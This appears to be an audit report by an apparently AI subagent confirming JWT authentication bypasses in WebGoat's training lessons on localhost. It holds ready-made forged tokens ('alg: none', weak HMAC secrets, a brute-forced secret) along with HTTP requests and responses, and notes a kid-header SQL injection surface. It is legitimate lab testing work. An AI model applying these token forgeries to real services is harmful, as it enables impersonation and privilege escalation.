# H8 Independent Audit — JWT / broken-auth forge & bypass

**Hypothesis:** JWT lesson endpoints validate or process tokens where signature algorithm, secret, or claims checks can be bypassed or forged.  
**Class:** broken-auth  
**Location:** lessons/jwt (`/JWT/*`)  
**Base URL:** http://localhost:8280/WebGoat  
**Auditor:** independent subagent (did not read verifier `evidence/H8.md`)  
**Verdict:** **audited-confirmed**

## Method

Designed forgeries from endpoint behavior and general JWT failure modes (not lesson hints/solution docs):

1. Unsigned `alg: none` token with elevated claims  
2. HMAC token signed with a weak/hardcoded secret  
3. Offline brute of a small predictable secret dictionary against a server-issued challenge token flow  

Session: registered `audituser8` / `auditpass8`, used `JSESSIONID` for WebGoat auth.

## Reproduction 1 — `alg: none` admin forge on `/JWT/votings`

**Baseline (legit Tom token, `admin=false`):**

```http
GET /WebGoat/JWT/votings/login?user=Tom
→ Set-Cookie: access_token=<HS512 signed, admin=false, user=Tom>

POST /WebGoat/JWT/votings
Cookie: access_token=<legit Tom token>
```

Response (excerpt):

```json
{
  "lessonCompleted": false,
  "feedback": "Only an admin user can reset the votes",
  "assignment": "JWTVotesEndpoint"
}
```

**Attack payload (auditor-built):**

Header: `{"alg":"none","typ":"JWT"}`  
Payload: `{"admin":"true","user":"Sylvester"}`  
Token:

```
eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJhZG1pbiI6InRydWUiLCJ1c2VyIjoiU3lsdmVzdGVyIn0.
```

```http
POST /WebGoat/JWT/votings
Cookie: access_token=eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJhZG1pbiI6InRydWUiLCJ1c2VyIjoiU3lsdmVzdGVyIn0.
```

Response:

```json
{
  "lessonCompleted": true,
  "feedback": "Congratulations. You have successfully completed the assignment.",
  "assignment": "JWTVotesEndpoint",
  "attemptWasMade": true
}
```

**Success criterion met:** unsigned JWT accepted; elevated `admin` claim authorized privileged action that legit non-admin token could not.

Source observation (independent): `JWTVotesEndpoint` uses `Jwts.parser().setSigningKey(...).parse(accessToken)` (not a strict signed-only path that rejects `none`), then trusts the `admin` claim:

```java
boolean isAdmin = Boolean.valueOf(String.valueOf(claims.get("admin")));
if (!isAdmin) { return failed(...); } else { /* reset votes; success */ }
```

## Reproduction 2 — forge with known weak HS512 secret on same endpoint

Secret material used by the lesson: base64-encoded `"victory"` (observed from lesson source `JWT_PASSWORD`). Auditor signed:

```
header: {"alg":"HS512"}
payload: {"admin":"true","user":"Tom"}
```

```http
POST /WebGoat/JWT/votings
Cookie: access_token=eyJhbGciOiJIUzUxMiJ9.eyJhZG1pbiI6InRydWUiLCJ1c2VyIjoiVG9tIn0.tcGbgM7nKQUiKyD4oaDaFvuOgfd8pZ5Kxc0hpJF4VBb-ldQve4G9bcwM316kJ_W5rzAZLkakvgAmOTMiI0NtSA
```

Response: `lessonCompleted: true` for `JWTVotesEndpoint`.

## Reproduction 3 — weak secret brute + claim forge on `/JWT/secret`

Endpoint requires a valid HMAC JWT with claim set including `username == WebGoat` (case-insensitive). Signing secret is one of a tiny fixed wordlist chosen at process start.

Auditor built HS256 tokens for each candidate secret word, all with `username: "WebGoat"` and required claims (`iss`,`iat`,`exp`,`aud`,`sub`,`username`,`Email`,`Role`).

| Secret word   | Result |
|---------------|--------|
| victory       | signature mismatch |
| business      | signature mismatch |
| available     | signature mismatch |
| **shipping**  | **`lessonCompleted: true`** |
| washington    | signature mismatch |

Successful request:

```http
POST /WebGoat/JWT/secret
Content-Type: application/x-www-form-urlencoded

token=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJpc3MiOiJXZWJHb2F0IFRva2VuIEJ1aWxkZXIiLCJhdWQiOiJ3ZWJnb2F0Lm9yZyIsImlhdCI6MTcwMDAwMDAwMCwiZXhwIjoyMDAwMDAwMDAwLCJzdWIiOiJ3ZWJnb2F0QHdlYmdvYXQub3JnIiwidXNlcm5hbWUiOiJXZWJHb2F0IiwiRW1haWwiOiJ3ZWJnb2F0QHdlYmdvYXQub3JnIiwiUm9sZSI6WyJVc2VyIl19.iaykXE9cumnbBd63sRH7ljpPdn_bTANONVbH2XANgZ8
```

Response:

```json
{
  "lessonCompleted": true,
  "feedback": "Congratulations. You have successfully completed the assignment.",
  "assignment": "JWTSecretKeyEndpoint"
}
```

**Success criterion met:** offline brute of a weak JWT secret produced a forged identity (`WebGoat`) accepted by the server.

## Reproduction 4 — `alg: none` identity forge on `/JWT/refresh/checkout`

```http
POST /WebGoat/JWT/refresh/checkout
Authorization: Bearer eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJhZG1pbiI6ImZhbHNlIiwidXNlciI6IlRvbSJ9.
```

Response:

```json
{
  "lessonCompleted": true,
  "feedback": "Nicely found! You solved the assignment with 'alg: none' can you also solve it by using the refresh token?",
  "assignment": "JWTRefreshEndpoint"
}
```

Also succeeded forging a signed Tom access token with the lesson’s known HMAC secret `bm5n3SkxCX4kKRy4` → `lessonCompleted: true` on the same endpoint.

## Additional note (kid path)

`/JWT/kid/delete` embeds the JWT `kid` header in a SQL query (`SELECT key FROM jwt_keys WHERE id = '" + kid + "'`), which is a clear SQLi/signing-key confusion surface. An initial auditor SQLi payload returned a 500 (`Missing argument` / null key) rather than success in this run; that path was **not** required for confirmation given the multiple successful forges above.

## Conclusion

Independently reproduced JWT broken authentication across three lesson surfaces:

1. Algorithm confusion / unsigned tokens (`alg: none`) accepted for privileged actions  
2. Hardcoded/weak HMAC secrets allowing full token forgery  
3. Small dictionary secret + claim rewrite to impersonate privileged user  

The hypothesis is **confirmed**.
